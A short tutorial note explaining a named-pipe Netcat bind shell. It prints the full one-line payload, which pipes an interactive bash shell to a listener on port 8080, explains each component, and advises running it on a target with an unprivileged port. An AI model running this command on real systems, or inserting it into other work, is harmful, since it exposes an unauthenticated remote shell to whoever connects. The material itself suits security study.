# Bind Shell

## Overview

A bind shell listens for an incoming connection and exposes a shell to whoever connects. This note explains a named pipe bind shell payload.

## Key Concepts

The payload is:

```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l 0.0.0.0 8080 > /tmp/f
```

### Explanation of the Payload

- `rm -f /tmp/f` — Removes any existing named pipe file at `/tmp/f`. This ensures the script can create a new named pipe without conflicts.
- `mkfifo /tmp/f` — Creates a named pipe, or FIFO, at `/tmp/f`. Named pipes allow two-way communication between processes. Here it acts as a conduit for input and output.
- `cat /tmp/f` — Reads data from the named pipe. It waits for input that can be sent through the pipe.
- `| bash -i 2>&1` — The output of `cat` is piped to a shell instance (`bash -i`). This allows the attacker to execute commands interactively. The `2>&1` redirects standard error to standard output, so error messages are returned to the attacker.
- `| nc -l 0.0.0.0 8080` — Starts Netcat in listen mode (`-l`) on all interfaces (`0.0.0.0`) and port `8080`. The shell is exposed to the attacker once they connect to this port.
- `> /tmp/f` — Sends the output back into the named pipe. This allows bidirectional communication.

## Practical Steps / Commands

Run the payload on the target. It listens for incoming connections and exposes a bash shell.

Ports below 1024 require Netcat to be executed with elevated privileges. Using port 8080 avoids this.

## Key Takeaways

- In a bind shell, the target listens and the attacker connects.
- The named pipe `/tmp/f` carries data in both directions.
- Use a port above 1024 to avoid needing elevated privileges.
